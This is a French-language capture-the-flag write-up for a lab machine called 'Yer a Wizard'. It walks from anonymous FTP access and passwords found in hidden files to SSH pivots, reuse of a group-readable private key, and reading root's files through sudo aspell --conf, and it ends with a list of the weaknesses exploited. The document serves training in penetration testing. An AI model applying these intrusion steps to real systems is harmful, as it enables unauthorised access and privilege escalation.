# Rapport — Yer a Wizard

## 1. Scan de la cible

IP de la cible :

```text
10.10.0.30
```

Nous avons commencé par identifier les services accessibles avec Nmap :

```bash
nmap -sC -sV -T4 10.10.0.30
```

Résultat important :

```text
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4
```

Nmap indique également :

```text
Anonymous FTP login allowed
```

Cela signifie que le serveur FTP autorise une connexion sans compte utilisateur classique.

---

## 2. Connexion FTP et énumération

Nous avons essayé de nous connecter au service FTP :

```bash
ftp 10.10.0.30
```

Puis utilisé :

```text
Name: anonymous
```

Nous avons listé les fichiers, y compris les fichiers cachés :

```text
ls -la
```

Deux éléments intéressants ont été trouvés : le fichier `.hidden` et un sous-dossier inhabituel nommé `...` contenant `.reallyHidden`.

---

## 3. Lecture des fichiers cachés

Nous avons récupéré le contenu de `.reallyHidden` :

```bash
get .reallyHidden -
```

Contenu :

```text
FINE! My password is IAlreadySaidTooMuch
```

Nous obtenons donc un mot de passe valide :

```text
IAlreadySaidTooMuch
```

---

## 4. Connexion SSH avec l'utilisateur `hagrid`

Nous avons tenté une connexion SSH :

```bash
ssh hagrid@10.10.0.43
```

Mot de passe utilisé :

```text
IAlreadySaidTooMuch
```

Nous obtenons un shell sur la machine. Nous avons lu le fichier `user.txt` qui contenait une chaîne en Base64. Après trois décodages successifs, nous avons obtenu le premier flag :

```text
{EPI-masked-flag}
```

---

## 5. Résolution de l'énigme et pivot vers `dumbledore`

Dans le dossier de `hagrid`, le fichier `riddle.txt` n'était pas lisible. Nous avons modifié ses permissions :

```bash
chmod 644 /home/hagrid/riddle.txt
```

La lecture de l'énigme nous a fourni une chaîne encodée. Une fois décodée de l'hexadécimal, elle a révélé le mot de passe de `dumbledore` :

```text
ByMerlinBeard!
```

Nous nous sommes connectés en SSH avec ce compte :

```bash
ssh dumbledore@10.10.0.22
```

---

## 6. Exploitation du groupe `headmaster`

En vérifiant les groupes de `dumbledore`, nous avons vu qu'il appartenait au groupe `headmaster`.
Nous avons inspecté le dossier SSH de l'utilisateur `harry` :

```bash
ls -la /home/harry/.ssh
```

Le fichier `id_ed25519` (clé privée) était lisible par le groupe `headmaster`. Nous avons copié et reconstruit proprement cette clé dans `/tmp/harry.key`, puis sécurisé ses permissions :

```bash
chmod 600 /tmp/harry.key
```

Nous nous sommes connectés localement en tant que `harry` :

```bash
ssh -i /tmp/harry.key harry@127.0.0.1
```

---

## 7. Élévation de privilèges avec `aspell`

Nous avons vérifié les droits sudo de `harry` :

```bash
sudo -l
```

Résultat :

```text
(root) NOPASSWD: /usr/bin/aspell
```

Nous avons forcé `aspell` à lire le fichier cible en l'exécutant en tant que root :

```bash
sudo /usr/bin/aspell --conf=/root/root.txt
```

Le programme a retourné une erreur contenant le contenu encodé du fichier. Après décodage final, nous avons obtenu le flag root.

---

# Chaîne complète d'exploitation

```text
Nmap
 ↓
FTP anonyme
 ↓
.reallyHidden
 ↓
mot de passe : IAlreadySaidTooMuch
 ↓
SSH hagrid (obtention de user.txt)
 ↓
chmod riddle.txt + décodage hexadécimal
 ↓
mot de passe : ByMerlinBeard!
 ↓
SSH dumbledore
 ↓
accès via groupe headmaster (id_ed25519 de harry)
 ↓
SSH harry
 ↓
sudo -l (aspell)
 ↓
lecture indirecte de /root/root.txt via --conf
 ↓
flag root
```

# Faiblesses utilisées

* **FTP anonyme** : Permet l'accès non authentifié à des répertoires contenant des informations sensibles.
* **Mots de passe en clair** : Stockage de mots de passe dans des fichiers cachés (`.reallyHidden`) et des fichiers textes locaux (`riddle.txt`).
* **Permissions faibles sur clé SSH** : La clé privée de `harry` était lisible par le groupe `headmaster`, compromettant l'isolation entre les utilisateurs.
* **Configuration Sudo permissive** : L'autorisation d'exécuter `aspell` en root sans mot de passe a permis la lecture arbitraire de fichiers protégés (File Read) via le détournement de l'option `--conf`.
